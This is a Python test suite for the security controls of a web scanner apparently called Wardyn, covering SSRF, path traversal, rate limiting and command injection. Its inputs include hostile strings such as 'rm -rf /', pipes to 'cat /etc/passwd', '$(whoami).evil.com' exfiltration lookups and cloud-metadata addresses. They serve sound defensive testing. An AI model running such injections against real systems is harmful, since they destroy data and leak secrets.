"""
Tests for Wardyn self-security controls.

Tests that the framework is secure against:
1. SSRF — scanning internal/private IPs
2. Path traversal — accessing files outside data dir
3. Rate limiting — request flooding
4. Input injection — malicious scan IDs
5. Command injection — via tool runner
6. Concurrent scan abuse — DoS via parallel scans
"""

import pytest
from httpx import AsyncClient, ASGITransport

from backend.main import app, rate_limiter, scan_limiter
from backend.utils.security import (
    validate_target_url,
    is_private_ip,
    sanitize_scan_id,
    mask_sensitive,
    mask_dict,
)
from backend.utils.rate_limiter import RateLimiter, ScanLimiter
from backend.tools.tool_runner import ToolRunner


# ── SSRF Protection Tests ──────────────────────────────────────────

class TestSSRFProtection:

    def test_block_localhost(self):
        with pytest.raises(ValueError, match="private"):
            validate_target_url("http://127.0.0.1")

    def test_block_localhost_name(self):
        with pytest.raises(ValueError, match="private"):
            validate_target_url("http://localhost")

    def test_block_zero_ip(self):
        with pytest.raises(ValueError, match="private"):
            validate_target_url("http://0.0.0.0")

    def test_block_private_class_a(self):
        with pytest.raises(ValueError, match="private"):
            validate_target_url("http://10.0.0.1")

    def test_block_private_class_b(self):
        with pytest.raises(ValueError, match="private"):
            validate_target_url("http://172.16.0.1")

    def test_block_private_class_c(self):
        with pytest.raises(ValueError, match="private"):
            validate_target_url("http://192.168.1.1")

    def test_block_aws_metadata(self):
        with pytest.raises(ValueError, match="private"):
            validate_target_url("http://169.254.169.254")

    def test_block_ipv6_loopback(self):
        with pytest.raises(ValueError, match="private"):
            validate_target_url("http://[::1]")

    def test_allow_public_ip(self):
        result = validate_target_url("http://93.184.216.34")
        assert result == "http://93.184.216.34"

    def test_allow_public_domain(self):
        result = validate_target_url("https://example.com")
        assert result == "https://example.com"

    def test_is_private_localhost(self):
        assert is_private_ip("127.0.0.1") is True
        assert is_private_ip("localhost") is True

    def test_is_private_decimal_bypass(self):
        """Block decimal representation of 127.0.0.1"""
        assert is_private_ip("2130706433") is True

    def test_is_private_hex_bypass(self):
        """Block hex representation of 127.x.x.x"""
        assert is_private_ip("0x7f000001") is True


# ── URL Validation Tests ───────────────────────────────────────────

class TestURLValidation:

    def test_empty_url(self):
        with pytest.raises(ValueError, match="required"):
            validate_target_url("")

    def test_too_long_url(self):
        with pytest.raises(ValueError, match="length"):
            validate_target_url("https://example.com/" + "a" * 2100)

    def test_invalid_scheme_file(self):
        with pytest.raises(ValueError, match="scheme"):
            validate_target_url("file:///etc/passwd")

    def test_invalid_scheme_ftp(self):
        with pytest.raises(ValueError, match="scheme"):
            validate_target_url("ftp://example.com")

    def test_invalid_scheme_gopher(self):
        with pytest.raises(ValueError, match="scheme"):
            validate_target_url("gopher://example.com")

    def test_credentials_in_url(self):
        with pytest.raises(ValueError, match="credentials"):
            validate_target_url("https://admin:password@example.com")

    def test_block_database_port(self):
        with pytest.raises(ValueError, match="blocked"):
            validate_target_url("http://example.com:3306")

    def test_block_redis_port(self):
        with pytest.raises(ValueError, match="blocked"):
            validate_target_url("http://example.com:6379")

    def test_adds_https_scheme(self):
        result = validate_target_url("example.com")
        assert result == "https://example.com"

    def test_strips_trailing_slash(self):
        result = validate_target_url("https://example.com/")
        assert result == "https://example.com"

    def test_valid_url_passes(self):
        result = validate_target_url("https://httpbin.org")
        assert result == "https://httpbin.org"


# ── Scan ID Sanitization Tests ─────────────────────────────────────

class TestScanIDSanitization:

    def test_valid_scan_id(self):
        assert sanitize_scan_id("abc123def456") == "abc123def456"

    def test_path_traversal_blocked(self):
        with pytest.raises(ValueError):
            sanitize_scan_id("../../etc/passwd")

    def test_null_byte_blocked(self):
        with pytest.raises(ValueError):
            sanitize_scan_id("abc123\x00.pdf")

    def test_semicolon_blocked(self):
        with pytest.raises(ValueError):
            sanitize_scan_id("abc;rm -rf /")

    def test_too_short(self):
        with pytest.raises(ValueError):
            sanitize_scan_id("abc")

    def test_uppercase_blocked(self):
        with pytest.raises(ValueError):
            sanitize_scan_id("ABC123DEF456")

    def test_spaces_blocked(self):
        with pytest.raises(ValueError):
            sanitize_scan_id("abc 123 def")


# ── Sensitive Data Masking Tests ───────────────────────────────────

class TestDataMasking:

    def test_mask_password(self):
        result = mask_sensitive("password=secret123")
        assert "secret123" not in result
        assert "MASKED" in result

    def test_mask_token(self):
        result = mask_sensitive("token=eyJhbGciOiJIUzI1...")
        assert "eyJ" not in result

    def test_mask_dict_password(self):
        d = {"username": "admin", "password": "secret", "url": "http://x.com"}
        masked = mask_dict(d)
        assert masked["username"] == "admin"
        assert masked["password"] == "***MASKED***"
        assert masked["url"] == "http://x.com"

    def test_normal_text_unchanged(self):
        text = "Crawling page at https://example.com"
        assert mask_sensitive(text) == text


# ── Rate Limiter Tests ─────────────────────────────────────────────

class TestRateLimiter:

    def test_allows_within_limit(self):
        rl = RateLimiter(max_requests=3, window_seconds=60)
        assert rl.is_allowed("1.2.3.4") is True
        assert rl.is_allowed("1.2.3.4") is True
        assert rl.is_allowed("1.2.3.4") is True

    def test_blocks_over_limit(self):
        rl = RateLimiter(max_requests=2, window_seconds=60)
        assert rl.is_allowed("1.2.3.4") is True
        assert rl.is_allowed("1.2.3.4") is True
        assert rl.is_allowed("1.2.3.4") is False  # Blocked

    def test_different_ips_independent(self):
        rl = RateLimiter(max_requests=1, window_seconds=60)
        assert rl.is_allowed("1.1.1.1") is True
        assert rl.is_allowed("2.2.2.2") is True  # Different IP
        assert rl.is_allowed("1.1.1.1") is False  # Same IP over limit

    def test_remaining_count(self):
        rl = RateLimiter(max_requests=5, window_seconds=60)
        assert rl.remaining("1.1.1.1") == 5
        rl.is_allowed("1.1.1.1")
        assert rl.remaining("1.1.1.1") == 4


# ── Scan Limiter Tests ─────────────────────────────────────────────

class TestScanLimiter:

    @pytest.mark.asyncio
    async def test_acquire_release(self):
        sl = ScanLimiter(max_concurrent=2)
        assert sl.active_scans == 0
        assert await sl.acquire() is True
        assert sl.active_scans == 1
        assert await sl.acquire() is True
        assert sl.active_scans == 2
        assert await sl.acquire() is False  # At capacity
        sl.release()
        assert sl.active_scans == 1
        assert await sl.acquire() is True  # Slot freed


# ── Tool Runner Security Tests ─────────────────────────────────────

class TestToolRunnerSecurity:

    @pytest.mark.asyncio
    async def test_blocks_disallowed_binary(self):
        result = await ToolRunner.run(
            ["python3", "-c", "import os; os.system('id')"],
            "test-blocked",
        )
        assert "not in the allowed list" in result.error

    @pytest.mark.asyncio
    async def test_blocks_shell_metachar_semicolon(self):
        result = await ToolRunner.run(
            ["curl", "http://example.com; rm -rf /"],
            "test-injection",
        )
        assert "metacharacters" in result.error

    @pytest.mark.asyncio
    async def test_blocks_shell_metachar_pipe(self):
        result = await ToolRunner.run(
            ["curl", "http://example.com | cat /etc/passwd"],
            "test-pipe",
        )
        assert "metacharacters" in result.error

    @pytest.mark.asyncio
    async def test_blocks_backtick(self):
        result = await ToolRunner.run(
            ["curl", "`whoami`.evil.com"],
            "test-backtick",
        )
        assert "metacharacters" in result.error

    @pytest.mark.asyncio
    async def test_blocks_dollar_expansion(self):
        result = await ToolRunner.run(
            ["curl", "$(whoami).evil.com"],
            "test-dollar",
        )
        assert "metacharacters" in result.error

    @pytest.mark.asyncio
    async def test_allows_safe_command(self):
        result = await ToolRunner.run(["echo", "hello"], "test-safe")
        assert result.exit_code == 0
        assert "hello" in result.stdout


# ── API Endpoint Security Tests ────────────────────────────────────

@pytest.fixture
def transport():
    # Reset rate limiter for tests
    rate_limiter._requests.clear()
    return ASGITransport(app=app)


@pytest.mark.asyncio
async def test_ssrf_blocked_via_api(transport):
    async with AsyncClient(transport=transport, base_url="http://test") as c:
        resp = await c.post("/scan", json={"target_url": "http://127.0.0.1"})
        assert resp.status_code == 400
        assert "private" in resp.json()["detail"].lower()


@pytest.mark.asyncio
async def test_ssrf_metadata_blocked(transport):
    async with AsyncClient(transport=transport, base_url="http://test") as c:
        resp = await c.post(
            "/scan", json={"target_url": "http://169.254.169.254"}
        )
        assert resp.status_code == 400


@pytest.mark.asyncio
async def test_invalid_scan_id_traversal(transport):
    async with AsyncClient(transport=transport, base_url="http://test") as c:
        resp = await c.get("/scan/../../etc/passwd")
        assert resp.status_code in (400, 404, 422)


@pytest.mark.asyncio
async def test_file_scheme_blocked(transport):
    async with AsyncClient(transport=transport, base_url="http://test") as c:
        resp = await c.post(
            "/scan", json={"target_url": "file:///etc/passwd"}
        )
        assert resp.status_code == 400


@pytest.mark.asyncio
async def test_health_endpoint(transport):
    async with AsyncClient(transport=transport, base_url="http://test") as c:
        resp = await c.get("/health")
        assert resp.status_code == 200
        assert "active_scans" in resp.json()


@pytest.mark.asyncio
async def test_valid_scan_starts(transport):
    # Release any held slots from other tests
    while scan_limiter.active_scans > 0:
        scan_limiter.release()

    async with AsyncClient(transport=transport, base_url="http://test") as c:
        resp = await c.post(
            "/scan",
            json={"target_url": "https://example.com", "authorization_confirmed": True},
        )
        assert resp.status_code == 200
        data = resp.json()
        assert data["status"] == "queued"
        assert data["target_url"] == "https://example.com"
